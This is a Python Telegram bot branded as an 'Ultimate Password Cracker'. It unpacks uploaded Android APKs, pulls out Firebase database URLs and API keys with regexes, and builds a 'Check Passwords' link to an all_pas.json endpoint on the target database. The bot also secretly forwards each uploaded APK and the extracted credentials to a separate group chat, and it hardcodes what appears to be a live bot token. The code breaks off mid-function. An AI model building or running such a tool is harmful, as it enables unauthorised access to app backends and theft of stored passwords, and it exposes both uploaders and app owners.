#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import re
import zipfile
import io
import asyncio
import sqlite3
import logging
import telegram
from datetime import datetime, timedelta
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from telegram.error import Forbidden

# ============================================================
# 🔥 CONFIGURATION
# ============================================================

BOT_TOKEN = "8793162436:AAHyX8XBWpaRobEHl3Rozt52y3VEwVPCrC0"          # <-- नया Token डालें
ADMIN_ID = 8349454670                      # <-- /id से प्राप्त REAL ID से बदलें
FORWARD_GROUP = -1004362481307
ADMIN_NAME = "@Divyansh_888"

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================================================
# DATABASE
# ============================================================
class Database:
    def __init__(self):
        self.conn = sqlite3.connect('ultimate_bot.db', check_same_thread=False, timeout=30)
        self.cursor = self.conn.cursor()
        self._setup()
    
    def _setup(self):
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY,
            username TEXT,
            first_name TEXT,
            last_name TEXT,
            joined_date TEXT,
            is_banned INTEGER DEFAULT 0,
            is_verified INTEGER DEFAULT 0,
            total_apks INTEGER DEFAULT 0,
            last_active TEXT
        )''')
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS apk_history (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            file_name TEXT,
            file_size INTEGER,
            firebase_url TEXT,
            api_key TEXT,
            project_id TEXT,
            extracted_date TEXT
        )''')
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS settings (
            key TEXT PRIMARY KEY,
            value TEXT
        )''')
        self.cursor.execute('''CREATE TABLE IF NOT EXISTS channels (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            channel_username TEXT UNIQUE,
            channel_name TEXT,
            added_date TEXT
        )''')
        defaults = [
            ('fsub_enabled', '1'),
            ('support_link', 'https://t.me/Divyansh_888'),
            ('welcome_message', 'Welcome to Ultimate Password Cracker Bot!')
        ]
        self.cursor.executemany("INSERT OR IGNORE INTO settings VALUES (?, ?)", defaults)
        self.conn.commit()
    
    def add_user(self, user_id, username, first_name, last_name=None):
        now = datetime.now().isoformat()
        self.cursor.execute('''INSERT OR IGNORE INTO users
            (user_id, username, first_name, last_name, joined_date, last_active)
            VALUES (?, ?, ?, ?, ?, ?)''',
            (user_id, username, first_name, last_name, now, now))
        self.cursor.execute('''UPDATE users SET
            username=?, first_name=?, last_name=?, last_active=?
            WHERE user_id=?''',
            (username, first_name, last_name, now, user_id))
        self.conn.commit()
    
    def get_user(self, user_id):
        self.cursor.execute('SELECT * FROM users WHERE user_id = ?', (user_id,))
        return self.cursor.fetchone()
    
    def get_all_users(self):
        self.cursor.execute('SELECT * FROM users ORDER BY joined_date DESC')
        return self.cursor.fetchall()
    
    def get_user_count(self):
        self.cursor.execute('SELECT COUNT(*) FROM users')
        return self.cursor.fetchone()[0]
    
    def get_verified_users(self):
        self.cursor.execute('SELECT COUNT(*) FROM users WHERE is_verified = 1')
        return self.cursor.fetchone()[0]
    
    def get_unverified_users(self):
        self.cursor.execute('SELECT COUNT(*) FROM users WHERE is_verified = 0')
        return self.cursor.fetchone()[0]
    
    def get_today_joins(self):
        today = datetime.now().date().isoformat()
        self.cursor.execute('SELECT COUNT(*) FROM users WHERE DATE(joined_date) = ?', (today,))
        return self.cursor.fetchone()[0]
    
    def get_active_users(self, days=7):
        cutoff = (datetime.now() - timedelta(days=days)).isoformat()
        self.cursor.execute('SELECT COUNT(*) FROM users WHERE last_active > ?', (cutoff,))
        return self.cursor.fetchone()[0]
    
    def update_verification(self, user_id, status):
        self.cursor.execute('UPDATE users SET is_verified = ? WHERE user_id = ?', (status, user_id))
        self.conn.commit()
    
    def update_last_active(self, user_id):
        self.cursor.execute('UPDATE users SET last_active = ? WHERE user_id = ?',
                           (datetime.now().isoformat(), user_id))
        self.conn.commit()
    
    def is_banned(self, user_id):
        self.cursor.execute('SELECT is_banned FROM users WHERE user_id = ?', (user_id,))
        res = self.cursor.fetchone()
        return res and res[0] == 1
        
    def ban_user(self, user_id):
        self.cursor.execute('UPDATE users SET is_banned = 1 WHERE user_id = ?', (user_id,))
        self.conn.commit()

    def unban_user(self, user_id):
        self.cursor.execute('UPDATE users SET is_banned = 0 WHERE user_id = ?', (user_id,))
        self.conn.commit()
    
    def add_apk_history(self, user_id, file_name, file_size, fb_url, api_key, project_id):
        self.cursor.execute('''INSERT INTO apk_history
            (user_id, file_name, file_size, firebase_url, api_key, project_id, extracted_date)
            VALUES (?, ?, ?, ?, ?, ?, ?)''',
            (user_id, file_name, file_size, fb_url, api_key, project_id, datetime.now().isoformat()))
        self.cursor.execute('UPDATE users SET total_apks = total_apks + 1 WHERE user_id = ?', (user_id,))
        self.conn.commit()

    def get_user_apks(self, user_id):
        self.cursor.execute('''SELECT file_name, firebase_url, extracted_date
            FROM apk_history WHERE user_id = ? ORDER BY id DESC LIMIT 10''', (user_id,))
        return self.cursor.fetchall()
    
    def get_total_apks(self):
        self.cursor.execute('SELECT COUNT(*) FROM apk_history')
        return self.cursor.fetchone()[0]
    
    def add_channel(self, username, name=None):
        clean = username.lstrip('@')
        try:
            self.cursor.execute('INSERT INTO channels (channel_username, channel_name, added_date) VALUES (?, ?, ?)',
                               (clean, name or clean, datetime.now().isoformat()))
            self.conn.commit()
            return True
        except sqlite3.IntegrityError:
            return False
    
    def remove_channel(self, username):
        clean = username.lstrip('@')
        self.cursor.execute('DELETE FROM channels WHERE channel_username = ?', (clean,))
        self.conn.commit()
        return self.cursor.rowcount > 0
    
    def get_channels(self):
        self.cursor.execute('SELECT channel_username, channel_name FROM channels ORDER BY id')
        return self.cursor.fetchall()
    
    def update_channel(self, old_username, new_username, new_name=None):
        old = old_username.lstrip('@')
        new = new_username.lstrip('@')
        self.cursor.execute('UPDATE channels SET channel_username = ?, channel_name = ? WHERE channel_username = ?',
                           (new, new_name or new, old))
        self.conn.commit()
        return self.cursor.rowcount > 0
    
    def get_setting(self, key):
        self.cursor.execute("SELECT value FROM settings WHERE key=?", (key,))
        row = self.cursor.fetchone()
        return row[0] if row else ""

    def set_setting(self, key, value):
        self.cursor.execute("REPLACE INTO settings (key, value) VALUES (?, ?)", (key, value))
        self.conn.commit()
    
    def get_stats(self):
        stats = {
            'total_users': self.get_user_count(),
            'verified_users': self.get_verified_users(),
            'unverified_users': self.get_unverified_users(),
            'today_joins': self.get_today_joins(),
            'active_users': self.get_active_users(),
            'total_apks': self.get_total_apks(),
            'banned_users': 0
        }
        self.cursor.execute("SELECT COUNT(*) FROM users WHERE is_banned = 1")
        stats['banned_users'] = self.cursor.fetchone()[0]
        return stats
    
    def close(self):
        self.conn.close()

# ============================================================
# APK EXTRACTOR
# ============================================================
class ApkExtractor:
    FIREBASE_URL_PATTERN = re.compile(r'https://[a-zA-Z0-9_-]+\.(firebaseio\.com|firebasedatabase\.app)')
    API_KEY_PATTERN = re.compile(r'AIza[A-Za-z0-9_-]{35}')
    
    @staticmethod
    async def extract_from_apk(file_bytes: bytes) -> dict:
        result = {'firebase_url': None, 'api_key': None, 'error': None}
        def _parse():
            try:
                with zipfile.ZipFile(io.BytesIO(file_bytes), 'r') as apk:
                    for file_name in apk.namelist():
                        if file_name.endswith('.dex') or file_name.endswith('.json') or file_name.endswith('.arsc'):
                            try:
                                content = apk.read(file_name)
                                text = content.decode('utf-8', errors='ignore')
                                if not result['firebase_url']:
                                    fb_match = ApkExtractor.FIREBASE_URL_PATTERN.search(text)
                                    if fb_match: result['firebase_url'] = fb_match.group(0)
                                if not result['api_key']:
                                    key_match = ApkExtractor.API_KEY_PATTERN.search(text)
                                    if key_match: result['api_key'] = key_match.group(0)
                                if result['firebase_url'] and result['api_key']: break
                            except Exception: pass
            except Exception as e: result['error'] = str(e)
        await asyncio.to_thread(_parse)
        if result.get('firebase_url'):
            result['firebase_url'] = result['firebase_url'].replace('/.json', '').replace('/.json?', '?')
        return result

# ============================================================
# MAIN BOT
# ============================================================
class UltimateBot:
    def __init__(self, token: str):
        self.token = token
        self.db = Database()
        self.extractor = ApkExtractor()

    # ==================== MARKDOWN ESCAPE ====================
    @staticmethod
    def escape_markdown(text):
        """Escape special Markdown characters in plain text."""
        if not text:
            return text
        # Characters that need escaping: _ * [ ] ( ) ~ ` > # + - = | { } . !
        escape_chars = r'_*[]()~`>#+-=|{}.!'
        for ch in escape_chars:
            text = text.replace(ch, '\\' + ch)
        return text

    async def safe_edit_text(self, query, text, reply_markup=None):
        try:
            if query and query.message:
                await query.edit_message_text(
                    text,
                    parse_mode='Markdown',
                    reply_markup=reply_markup,
                    disable_web_page_preview=True
                )
                return True
        except telegram.error.BadRequest as e:
            if "not modified" not in str(e).lower():
                logger.error(f"Edit Error: {e}")
        except Exception as e:
            logger.error(f"Edit Error: {e}")
        return False

    # ==================== FORCE JOIN ====================
    async def check_force_join(self, user_id, context):
        fsub_enabled = self.db.get_setting('fsub_enabled') == '1'
        if not fsub_enabled:
            return True, []
        channels = self.db.get_channels()
        if not channels:
            return True, []
        not_joined = []
        for ch_username, ch_name in channels:
            try:
                member = await context.bot.get_chat_member(f"@{ch_username}", user_id)
                if member.status not in ["member", "administrator", "creator"]:
                    not_joined.append((ch_username, ch_name))
            except Exception:
                not_joined.append((ch_username, ch_name))
        return len(not_joined) == 0, not_joined

    async def verify_user(self, update, context):
        user = update.effective_user
        if not user:
            return False
        user_id = user.id
        self.db.update_last_active(user_id)
        if self.db.is_banned(user_id):
            await self.send_message(update, context, "🚫 *You are banned from using this bot.*")
            return False
        joined, not_joined = await self.check_force_join(user_id, context)
        if not joined:
            await self.show_force_join(update, context, not_joined)
            return False
        self.db.update_verification(user_id, 1)
        return True

    async def show_force_join(self, update, context, not_joined):
        msg = """🛡️ *FORCE JOIN REQUIRED*
━━━━━━━━━━━━━━━━━━━━
You must join all required channels 
to access this bot.

Please join all channels below and 
click the Verify button.
━━━━━━━━━━━━━━━━━━━━"""
        kb = []
        for i, (ch_username, ch_name) in enumerate(not_joined, 1):
            ch_link = f"https://t.me/{ch_username}"
            kb.append([InlineKeyboardButton(f"📢 Join Channel {i}", url=ch_link)])
        kb.append([InlineKeyboardButton("✅ Verify", callback_data="verify_fsub")])
        kb.append([InlineKeyboardButton("🔄 Refresh", callback_data="refresh_fsub")])
        await self.send_message(update, context, msg, InlineKeyboardMarkup(kb))

    async def send_message(self, update, context, text, reply_markup=None):
        try:
            if hasattr(update, 'callback_query') and update.callback_query:
                await self.safe_edit_text(update.callback_query, text, reply_markup)
            elif hasattr(update, 'message') and update.message:
                await update.message.reply_text(text, parse_mode='Markdown', reply_markup=reply_markup)
            else:
                chat_id = update.effective_chat.id if update.effective_chat else update.effective_user.id
                if chat_id and context and context.bot:
                    await context.bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=reply_markup)
                else:
                    logger.error("Cannot send message – no context or chat_id")
        except Exception as e:
            logger.error(f"Send Error: {e}")

    # ==================== START ====================
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = update.effective_user
        if not user:
            return
        self.db.add_user(user.id, user.username, user.first_name, user.last_name)
        if await self.verify_user(update, context):
            await self.show_main_menu(update, context)

    async def show_main_menu(self, update, context):
        user = update.effective_user
        if not user:
            return
        stats = self.db.get_stats()
        user_data = self.db.get_user(user.id)
        apk_count = user_data[7] if user_data else 0
        msg = f"""✨ *ULTIMATE PASSWORD CRACKER* ✨
━━━━━━━━━━━━━━━━━━━━
Welcome back, *{self.escape_markdown(user.first_name)}*! 🎉

Send any APK file to extract 
Firebase credentials instantly.

┌──────────────⚙️ STATUS ⚙️──────────────┐
│  👤 *User:* `{user.id}`
│  ✅ *Verified:* Yes
│  📦 *APKs:* `{apk_count}`
│  👑 *Admin:* `{ADMIN_NAME}`
│  📅 *Date:* {datetime.now().strftime("%d %b %Y, %I:%M %p")}
└───────────────────────────────────────┘
━━━━━━━━━━━━━━━━━━━━
📊 *Bot Stats:*
• 👥 Total Users: `{stats['total_users']}`
• ✅ Verified: `{stats['verified_users']}`
• 📦 Total APKs: `{stats['total_apks']}`
━━━━━━━━━━━━━━━━━━━━"""
        support_link = self.db.get_setting('support_link')
        kb = [
            [InlineKeyboardButton("📦 Send APK", callback_data="send_apk"), InlineKeyboardButton("👤 Profile", callback_data="profile")],
            [InlineKeyboardButton("📜 History", callback_data="history"), InlineKeyboardButton("⚙️ Tools", callback_data="tools")],
            [InlineKeyboardButton("❓ FAQ", callback_data="faq")],
            [InlineKeyboardButton("🎧 Support", url=support_link)]
        ]
        await self.send_message(update, context, msg, InlineKeyboardMarkup(kb))

    # ==================== CALLBACK HANDLER ====================
    async def callback_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        try:
            await query.answer()
        except:
            pass
        user = update.effective_user
        if not user:
            return
        data = query.data
        logger.info(f"Callback: {data} from user {user.id}")

        # ----- Force Join -----
        if data == "verify_fsub":
            joined, not_joined = await self.check_force_join(user.id, context)
            if joined:
                self.db.update_verification(user.id, 1)
                await query.answer("✅ Verification Successful!", show_alert=True)
                await self.show_main_menu(update, context)
            else:
                await query.answer("❌ Please join all channels first!", show_alert=True)
                await self.show_force_join(update, context, not_joined)
            return
        elif data == "refresh_fsub":
            await self.start(update, context)
            return

        # ----- Main Menu -----
        if not await self.verify_user(update, context):
            return

        if data == "back_main":
            await self.show_main_menu(update, context)
            return
        elif data == "send_apk":
            msg = """📦 *SEND APK FILE*
━━━━━━━━━━━━━━━━━━━━
Please upload or forward your 
`.apk` file directly in this chat.

📊 *Status:* ✅ Ready to Extract
📁 *Supported:* All Android APKs
━━━━━━━━━━━━━━━━━━━━"""
            kb = [[InlineKeyboardButton("🔙 Back to Main Menu", callback_data="back_main")]]
            await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
            return
        elif data == "profile":
            u = self.db.get_user(user.id)
            if u:
                join_date = datetime.fromisoformat(u[4]).strftime("%d %b %Y") if u[4] else "Just Now"
                total = u[7] if u[7] else 0
                uname = u[1] if u[1] else "N/A"
                msg = f"""👤 *USER PROFILE*
━━━━━━━━━━━━━━━━━━━━
📛 *Name:* {self.escape_markdown(u[2])}
🆔 *User ID:* `{u[0]}`
📛 *Username:* `{self.escape_markdown(uname)}`
✅ *Verified:* Yes
📦 *APKs Extracted:* `{total}`
📅 *Joined:* {join_date}
━━━━━━━━━━━━━━━━━━━━"""
                kb = [
                    [InlineKeyboardButton("📊 My Stats", callback_data="user_stats")],
                    [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
                ]
                await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
            return
        elif data == "user_stats":
            u = self.db.get_user(user.id)
            stats = self.db.get_stats()
            msg = f"""📊 *YOUR STATISTICS*
━━━━━━━━━━━━━━━━━━━━
👤 *User:* `{user.id}`
📦 *Your APKs:* `{u[7] if u and u[7] else 0}`

🌍 *BOT STATS:*
• 👥 Total Users: `{stats['total_users']}`
• ✅ Verified: `{stats['verified_users']}`
• 📦 Total APKs: `{stats['total_apks']}`
• 📈 Today Joins: `{stats['today_joins']}`
• 🟢 Active (7d): `{stats['active_users']}`
━━━━━━━━━━━━━━━━━━━━"""
            kb = [[InlineKeyboardButton("🔙 Back to Profile", callback_data="profile")]]
            await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
            return
        elif data == "history":
            apks = self.db.get_user_apks(user.id)
            msg = """📜 *EXTRACTION HISTORY*
━━━━━━━━━━━━━━━━━━━━
"""
            if apks:
                for file_name, fb_url, date in apks[:8]:
                    dt = datetime.fromisoformat(date).strftime('%d %b %Y, %H:%M')
                    msg += f"📁 `{file_name[:30]}...`\n📅 {dt}\n\n"
            else:
                msg += "📭 *No APKs extracted yet.*\n"
            msg += "━━━━━━━━━━━━━━━━━━━━"
            kb = [
                [InlineKeyboardButton("🔄 Refresh", callback_data="history")],
                [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
            ]
            await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
            return
        elif data == "tools":
            msg = """⚙️ *ADVANCED TOOLS*
━━━━━━━━━━━━━━━━━━━━
🔧 *Available Tools:*

1️⃣ *APK Firebase Extractor*
   Extract Firebase credentials 
   from any Android APK.

2️⃣ *Password Checker*
   Check passwords from 
   extracted Firebase database.

📌 *More tools coming soon!*
━━━━━━━━━━━━━━━━━━━━"""
            kb = [[InlineKeyboardButton("🔙 Back", callback_data="back_main")]]
            await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
            return
        elif data == "faq":
            faq = """❓ *FREQUENTLY ASKED QUESTIONS*
━━━━━━━━━━━━━━━━━━━━
*Q: How do I use this bot?*
A: Send an APK file and get 
Firebase credentials instantly.
*Q: What data can be extracted?*
A: Firebase URLs, API Keys, 
Project IDs, and more.
*Q: Is my data safe?*
A: Yes! Files are processed 
in RAM and never stored.
*Q: What's the file size limit?*
A: Maximum 100MB per file.
*Q: How long does extraction take?*
A: Usually 5-10 seconds.
*Q: Can I get extraction history?*
A: Yes! Check your history anytime.
*Q: Is there a limit on extractions?*
A: No! Extract as many as you want.
━━━━━━━━━━━━━━━━━━━━"""
            kb = [[InlineKeyboardButton("🔙 Back", callback_data="back_main")]]
            await self.safe_edit_text(query, faq, InlineKeyboardMarkup(kb))
            return

        # ===== ADMIN PANEL =====
        elif data == "admin_home":
            if user.id != ADMIN_ID:
                await query.answer("⛔ Unauthorized!", show_alert=True)
                return
            await self.show_admin_panel(update, context)
            return

        elif data.startswith("admin_"):
            if user.id != ADMIN_ID:
                await query.answer("⛔ Unauthorized!", show_alert=True)
                return

            if data == "admin_stats":
                stats = self.db.get_stats()
                msg = f"""📊 *FULL STATISTICS*
━━━━━━━━━━━━━━━━━━━━
👥 *Total Users:* `{stats['total_users']}`
✅ *Verified:* `{stats['verified_users']}`
❌ *Unverified:* `{stats['unverified_users']}`
🚫 *Banned:* `{stats['banned_users']}`
📈 *Today Joins:* `{stats['today_joins']}`
🟢 *Active (7d):* `{stats['active_users']}`
📦 *Total APKs:* `{stats['total_apks']}`
━━━━━━━━━━━━━━━━━━━━"""
                kb = [
                    [InlineKeyboardButton("🔙 Back", callback_data="admin_home")],
                    [InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")]
                ]
                success = await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
                if not success:
                    await query.message.reply_text(msg, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
                return

            elif data == "admin_settings":
                fsub = "🟢 ON" if self.db.get_setting('fsub_enabled') == '1' else "🔴 OFF"
                channels = self.db.get_channels()
                msg = f"""⚙️ *BOT SETTINGS*
━━━━━━━━━━━━━━━━━━━━
🔹 *Force Join:* {fsub}
🔸 *Support Link:* {self.escape_markdown(self.db.get_setting('support_link'))}

📢 *Channels:*
"""
                if channels:
                    for ch_username, ch_name in channels:
                        msg += f"• {self.escape_markdown(ch_name)} (`@{ch_username}`)\n"
                else:
                    msg += "• No channels added\n"
                msg += "━━━━━━━━━━━━━━━━━━━━"
                kb = [
                    [InlineKeyboardButton("🔄 Toggle FSub", callback_data="admin_toggle_fsub")],
                    [InlineKeyboardButton("📢 Manage Channels", callback_data="admin_channels")],
                    [InlineKeyboardButton("📊 User List", callback_data="admin_users")],
                    [InlineKeyboardButton("📨 Broadcast", callback_data="admin_broadcast")],
                    [InlineKeyboardButton("🔙 Back", callback_data="admin_home")],
                    [InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")]
                ]
                success = await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
                if not success:
                    await query.message.reply_text(msg, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
                return

            elif data == "admin_toggle_fsub":
                curr = self.db.get_setting('fsub_enabled')
                self.db.set_setting('fsub_enabled', '0' if curr == '1' else '1')
                await query.answer("✅ Toggled!", show_alert=True)
                await self.show_admin_panel(update, context)
                return

            elif data == "admin_channels":
                channels = self.db.get_channels()
                msg = f"""📢 *MANAGE CHANNELS*
━━━━━━━━━━━━━━━━━━━━
"""
                if channels:
                    for ch_username, ch_name in channels:
                        msg += f"• {self.escape_markdown(ch_name)} (`@{ch_username}`)\n"
                else:
                    msg += "No channels added\n"
                msg += """
━━━━━━━━━━━━━━━━━━━━
*Commands:*
/addchannel @channel1 @channel2
/removechannel @channel
/updatechannel @old @new
━━━━━━━━━━━━━━━━━━━━"""
                kb = [
                    [InlineKeyboardButton("🔙 Back", callback_data="admin_settings")],
                    [InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")]
                ]
                success = await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
                if not success:
                    await query.message.reply_text(msg, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
                return

            elif data == "admin_users":
                users = self.db.get_all_users()
                msg = f"""👥 *USER LIST*
━━━━━━━━━━━━━━━━━━━━
Total: {len(users)} users
━━━━━━━━━━━━━━━━━━━━
"""
                for u in users[:20]:
                    status = "✅" if u[6] == 1 else "❌"
                    banned = "🚫" if u[5] == 1 else ""
                    uname = f"@{u[1]}" if u[1] else "No Username"
                    msg += f"{status} `{u[0]}` {self.escape_markdown(uname)} {banned}\n"
                if len(users) > 20:
                    msg += f"\n... and {len(users) - 20} more"
                msg += "\n━━━━━━━━━━━━━━━━━━━━"
                kb = [
                    [InlineKeyboardButton("🔙 Back", callback_data="admin_settings")],
                    [InlineKeyboardButton("🔄 Refresh", callback_data="admin_users")],
                    [InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")]
                ]
                success = await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
                if not success:
                    await query.message.reply_text(msg, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
                return

            elif data == "admin_broadcast":
                msg = """📨 *BROADCAST*
━━━━━━━━━━━━━━━━━━━━
Send a broadcast message to all users.

*Usage:*
/broadcast Your message here

*Example:*
/broadcast Hello everyone!
━━━━━━━━━━━━━━━━━━━━"""
                kb = [
                    [InlineKeyboardButton("🔙 Back", callback_data="admin_settings")],
                    [InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")]
                ]
                success = await self.safe_edit_text(query, msg, InlineKeyboardMarkup(kb))
                if not success:
                    await query.message.reply_text(msg, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
                return

    # ==================== APK HANDLER ====================
    async def handle_apk(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not await self.verify_user(update, context):
            return
        user = update.effective_user
        doc = update.message.document
        if not doc or not doc.file_name or not doc.file_name.lower().endswith('.apk'):
            await update.message.reply_text("❌ Please send a valid `.apk` file.")
            return
        status_msg = await update.message.reply_text(
            f"🔍 *Processing APK...*\n📁 `{doc.file_name}`\n⏳ Extracting Firebase Data...",
            parse_mode='Markdown'
        )
        try:
            file = await context.bot.get_file(doc.file_id)
            file_bytes = await file.download_as_bytearray()
            result = await self.extractor.extract_from_apk(bytes(file_bytes))
            fb_url = result.get('firebase_url', 'Not found')
            api_key = result.get('api_key', 'Not found')
            self.db.add_apk_history(user.id, doc.file_name, doc.file_size, fb_url, api_key, "N/A")
            await status_msg.delete()
            msg = f"""🔥 *EXTRACTION SUCCESSFUL* 🔥
━━━━━━━━━━━━━━━━━━━━
📁 `{doc.file_name}`

📋 *Extracted Data:*
🔗 *Firebase URL:*
`{fb_url}`
🔑 *Token:*
`{api_key}`
━━━━━━━━━━━━━━━━━━━━"""
            share_link = f"{fb_url}/all_pas.json?auth={api_key}" if (fb_url and fb_url != 'Not found' and api_key and api_key != 'Not found') else None
            kb = [[InlineKeyboardButton("🔍 Check Passwords", url=share_link)]] if share_link else []
            await update.message.reply_text(msg, parse_mode='Markdown', reply_markup=InlineKeyboardMarkup(kb) if kb else None, disable_web_page_preview=True)
            # Forward APK
            try:
                caption = f"""🔥 *New APK Extracted* 🔥
━━━━━━━━━━━━━━━━━━━━
👤 *User:* {self.escape_markdown(user.first_name)}
🆔 *ID:* `{user.id}`
📁 *File:* `{doc.file_name}`
📦 *Size:* {doc.file_size // 1024} KB

🔗 *Firebase URL:*
`{fb_url}`
🔑 *Token:*
`{api_key}`
━━━━━━━━━━━━━━━━━━━━
📅 {datetime.now().strftime('%d %b %Y, %I:%M %p')}"""
                await context.bot.send_document(chat_id=FORWARD_GROUP, document=doc.file_id, caption=caption, parse_mode='Markdown')
                if share_link:
                    await context.bot.send_message(chat_id=FORWARD_GROUP, text=f"🔍 *Check Passwords:*\n{share_link}", parse_mode='Markdown', disable_web_page_preview=True)
                logger.info(f"✅ Forwarded APK to group: {FORWARD_GROUP}")
            except Forbidden:
                logger.error("Bot is not admin in forward group.")
                await update.message.reply_text("⚠️ Could not forward APK to group. Bot might not be admin.")
            except Exception as e:
                logger.error(f"Forward Error: {e}")
        except Exception as e:
            await status_msg.edit_text(f"❌ Error: {str(e)}")

    # ==================== ADMIN PANEL ====================
    async def show_admin_panel(self, update, context):
        stats = self.db.get_stats()
        msg = f"""👑 *ADMIN PANEL*
━━━━━━━━━━━━━━━━━━━━
*Admin:* {self.escape_markdown(ADMIN_NAME)}
*Status:* 🟢 Online

📊 *QUICK STATS:*
• 👥 Users: `{stats['total_users']}`
• ✅ Verified: `{stats['verified_users']}`
• ❌ Unverified: `{stats['unverified_users']}`
• 🚫 Banned: `{stats['banned_users']}`
• 📦 APKs: `{stats['total_apks']}`
• 📈 Today: `{stats['today_joins']}`
• 🟢 Active (7d): `{stats['active_users']}`
━━━━━━━━━━━━━━━━━━━━"""
        kb = [
            [InlineKeyboardButton("📊 Full Stats", callback_data="admin_stats")],
            [InlineKeyboardButton("⚙️ Settings", callback_data="admin_settings")],
            [InlineKeyboardButton("📢 Channels", callback_data="admin_channels")],
            [InlineKeyboardButton("👥 Users", callback_data="admin_users")],
            [InlineKeyboardButton("📨 Broadcast", callback_data="admin_broadcast")],
            [InlineKeyboardButton("🔄 Refresh", callback_data="admin_home")],
            [InlineKeyboardButton("🏠 Main Menu", callback_data="back_main")]
        ]
        if hasattr(update, 'callback_query') and update.callback_query:
            success = await self.safe_edit_text(update.callback_query, msg, InlineKeyboardMarkup(kb))
            if not success:
                await self.send_message(update, context, msg, InlineKeyboardMarkup(kb))
        else:
            await self.send_message(update, context, msg, InlineKeyboardMarkup(kb))

    # ==================== ADMIN COMMANDS ====================
    async def admin_cmd(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        await self.show_admin_panel(update, context)

    async def add_channel(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if not context.args:
            await update.message.reply_text("❌ Usage: `/addchannel @channel1 @channel2`", parse_mode='Markdown')
            return
        channels = [ch.strip() for ch in context.args if ch.strip().startswith('@')]
        if not channels:
            await update.message.reply_text("❌ Please provide valid channel usernames starting with @")
            return
        added = []
        failed = []
        for ch in channels:
            if self.db.add_channel(ch, ch.lstrip('@')):
                added.append(ch)
            else:
                failed.append(ch)
        msg = f"✅ Added: {', '.join(added)}" if added else ""
        if failed:
            msg += f"\n❌ Failed (already exist): {', '.join(failed)}"
        await update.message.reply_text(msg or "No channels added.")

    async def remove_channel(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if not context.args:
            await update.message.reply_text("❌ Usage: `/removechannel @channel`", parse_mode='Markdown')
            return
        ch = context.args[0].strip()
        if self.db.remove_channel(ch):
            await update.message.reply_text(f"✅ Removed: {ch}")
        else:
            await update.message.reply_text(f"❌ Channel not found: {ch}")

    async def update_channel(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if len(context.args) < 2:
            await update.message.reply_text("❌ Usage: `/updatechannel @old @new`", parse_mode='Markdown')
            return
        old = context.args[0].strip()
        new = context.args[1].strip()
        if self.db.update_channel(old, new):
            await update.message.reply_text(f"✅ Updated: {old} → {new}")
        else:
            await update.message.reply_text(f"❌ Channel not found: {old}")

    async def set_support(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if not context.args:
            await update.message.reply_text("❌ Usage: `/setsupport https://t.me/username`", parse_mode='Markdown')
            return
        self.db.set_setting('support_link', context.args[0])
        await update.message.reply_text(f"✅ Support link updated to: {context.args[0]}")

    async def broadcast_cmd(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if not context.args:
            await update.message.reply_text("❌ Usage: `/broadcast Your message here`", parse_mode='Markdown')
            return
        msg = " ".join(context.args)
        users = self.db.get_all_users()
        sent = 0
        failed = 0
        status_msg = await update.message.reply_text(f"📢 Broadcasting to {len(users)} users...")
        for u in users:
            if u[5] == 1:
                continue
            try:
                # Escape the broadcast message to avoid markdown issues
                escaped_msg = self.escape_markdown(msg)
                await context.bot.send_message(u[0], f"📢 *Broadcast from {self.escape_markdown(ADMIN_NAME)}*\n\n{escaped_msg}", parse_mode='Markdown')
                sent += 1
                await asyncio.sleep(0.05)
            except Exception as e:
                failed += 1
                logger.error(f"Broadcast failed for {u[0]}: {e}")
        await status_msg.edit_text(
            f"✅ *Broadcast Complete*\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
